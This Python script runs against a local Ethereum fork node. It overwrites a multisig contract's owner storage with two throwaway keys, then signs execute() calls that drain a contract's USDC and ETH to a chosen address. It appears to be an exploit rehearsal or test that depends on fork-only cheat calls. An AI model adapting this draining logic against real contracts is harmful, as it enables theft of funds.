import sys,json,urllib.request; sys.path.insert(0,'.')  # q.py: keccak, encode and a node reader
from q import k,encode,decode,keccak
from eth_keys import keys
def L(m,*p):
    r=json.loads(urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:8599',json.dumps(dict(jsonrpc='2.0',id=1,method=m,params=list(p))).encode(),{'content-type':'application/json'}),timeout=60).read()); return r['result'] if 'result' in r else r['error']
H=lambda b:keccak.new(digest_bits=256,data=b).digest(); m=lambda a,s:'0x'+H(bytes.fromhex(a[2:].rjust(64,'0'))+s.to_bytes(32,'big')).hex()
W=lambda x:f'{x:064x}'; ad=lambda a:a[2:].rjust(64,'0'); one='0x'+W(1)
K=[keys.PrivateKey(bytes([i])*32) for i in(7,8)]; TA=[x.public_key.to_address() for x in K]
ST='0x'+'99'*20; TO='0x'+'ba'*20; PR='0x4c2f150fc90fed3d8281114c2349f1906cde5346'
for a in(ST,PR): L('anvil_impersonateAccount',a)
L('anvil_setBalance',ST,hex(10*10**18))
def tx(f,to,d,v=0):
    h=L('eth_sendTransaction',{'from':f,'to':to,'data':d,'value':hex(v),'gas':hex(1000000)})
    if not isinstance(h,str): return h
    import time
    for i in range(40):
        r=L('eth_getTransactionReceipt',h)
        if r: return r
        time.sleep(.5)
    raise SystemExit('no receipt '+h)
bal=lambda a:int(L('eth_getBalance',a,'latest'),16)/1e18

def rl(x):
    if isinstance(x,list): b=b''.join(rl(y) for y in x); return pre(b,0xc0)
    return x if len(x)==1 and x[0]<128 else pre(x,0x80)
def pre(b,o): 
    if len(b)<56: return bytes([o+len(b)])+b
    l=len(b).to_bytes((len(b).bit_length()+7)//8,'big'); return bytes([o+55+len(l)])+l+b
I=lambda n:n.to_bytes((n.bit_length()+7)//8,'big')
sel=lambda x:bytes.fromhex(k(x)[:8]); cl=lambda to,d,f=ST:L('eth_call',{'from':f,'to':to,'data':d},'latest')
M='0x9188db2825bd0ad76a2ba3aba21274428dc696e5'; C='0x0ae7106b8022a771bf1e81dcdd1eacd9a5814c94'; UC='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48'; UT='0xdac17f958d2ee523a2206206994597c13d831ec7'
KS=sorted(K,key=lambda x:int(x.public_key.to_address(),16))
def ex(inner,ks,frm=ST,to=C,nonce_of=None):
    fn=int(cl(M,'0x'+k('fullNonce(address)')[:8]+ad(nonce_of or frm)),16)
    raw=rl([I(fn),I(500*10**9),I(500000),bytes.fromhex(to[2:]),b'',inner,I(1),b'',b'']); h=H(raw); sg=[x.sign_msg_hash(h) for x in ks]
    return '0x'+(sel('execute(uint8[],bytes32[],bytes32[],bytes)')+encode(['uint8[]','bytes32[]','bytes32[]','bytes'],[[g.v+27 for g in sg],[g.r.to_bytes(32,'big') for g in sg],[g.s.to_bytes(32,'big') for g in sg],raw])).hex()

tb=lambda t,a:int(cl(t,'0x70a08231'+ad(a)),16)
for n in('withdraw(address[],uint256[])','withdrawToken(address,address[],uint256[])','callExternal(address,uint256,bytes)'): print(n,k(n)[:8])
for a in TA: L('anvil_setStorageAt',M,m(a,0),one)
v=tb(UC,C); e=int(L('eth_getBalance',C,'latest'),16); print('holds',e/1e18,v/1e6)
r=tx(ST,M,ex(sel('withdrawToken(address,address[],uint256[])')+encode(['address','address[]','uint256[]'],[UC,[TO],[v]]),KS)); print('USDC',r.get('status') if 'status' in r else r,tb(UC,TO)/1e6)
b0=bal(TO); r=tx(ST,M,ex(sel('withdraw(address[],uint256[])')+encode(['address[]','uint256[]'],[[TO],[e]]),KS)); print('ETH',r.get('status') if 'status' in r else r,bal(TO)-b0,'left',bal(C))
